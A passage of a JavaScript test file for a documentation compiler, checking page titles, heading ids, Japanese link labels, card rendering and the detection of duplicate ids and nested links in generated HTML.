  fs.writeFileSync(src, ':::tldr\n- a\n:::\n\n# Real Title\n\n## All\n\nx\n\n## dk-search\n\ny\n');
  const page = buildMarkdownFile(src, { kitCss: kit });
  fs.writeFileSync(src, '# 見出し\n\n## 設定する\n\n本文です。\n');
  const ja = buildMarkdownFile(src, { kitCss: kit });
  assert.equal(countOf(page, '<h1'), 1, 'the first H1 becomes the page title, once');
  assert.ok(page.includes('<title>Real Title</title>'));
  assert.match(page, /<header class="dk-header">[^\n]*<h1>Real Title<\/h1>/);
  assert.ok(page.includes('<h2 id="all-2">'));
  assert.ok(page.includes('<h2 id="dk-search-2">'));
  assert.deepEqual(checkPageHtml(page, kit), []);
  assert.ok(ja.includes('aria-label="設定するへのリンク"'));
  const dup = wrapBody('<p id="x">a</p><p id="x">b</p>', kit);
  assert.deepEqual(checkPageHtml(dup, kit), ['duplicate id: x (line 17)']);
});

test('a linked card whose body has its own link stays one card and keeps both links issue 152', () => {
  const kit = loadKitCss();
  const src = `${temporaryDirectory('dockit-compiler-')}/cards.md`;
  fs.writeFileSync(src, '# Cards\n\n:::cards 3\n### [Syntax guide](syntax.en.html)\nEvery directive with an example. [日本語版](syntax.html)\n\n### [Showcase](showcase/index.html)\nExample pages.\n:::\n');
  const page = buildMarkdownFile(src, { kitCss: kit });
  const grid = page.slice(page.indexOf('<div class="dk-cards">'), page.indexOf('</main>'));
  assert.doesNotMatch(grid, /<a\b(?:(?!<\/a>)[\s\S])*<a\b/, 'no link inside a link');
  assert.ok(grid.includes('<div class="dk-card"><h3 class="dk-card-title"><a href="syntax.en.html">Syntax guide</a></h3><p>Every directive with an example. <a href="syntax.html">日本語版</a></p></div>'), grid);
  assert.ok(grid.includes('<a class="dk-card" href="showcase/index.html">'), 'a card with no link in its body is still one link');
  assert.deepEqual(checkPageHtml(page, kit), []);
});

test('the page check flags a link inside a link, with its line issue 152', () => {
  const kit = loadKitCss();
  const nested = wrapBody('<p><a href="https://example.com/a">a <a href="https://example.com/b">b</a> c</a></p>', kit);
  const problems = checkPageHtml(nested, kit);
  assert.equal(problems.length, 1, problems.join('\n'));
  assert.match(problems[0], /^a link inside a link .*\(line 17\)/);
  assert.deepEqual(checkPageHtml(wrapBody('<p><a href="https://example.com/a">a</a> <a href="https://example.com/b">b</a></p>', kit), kit), []);
});
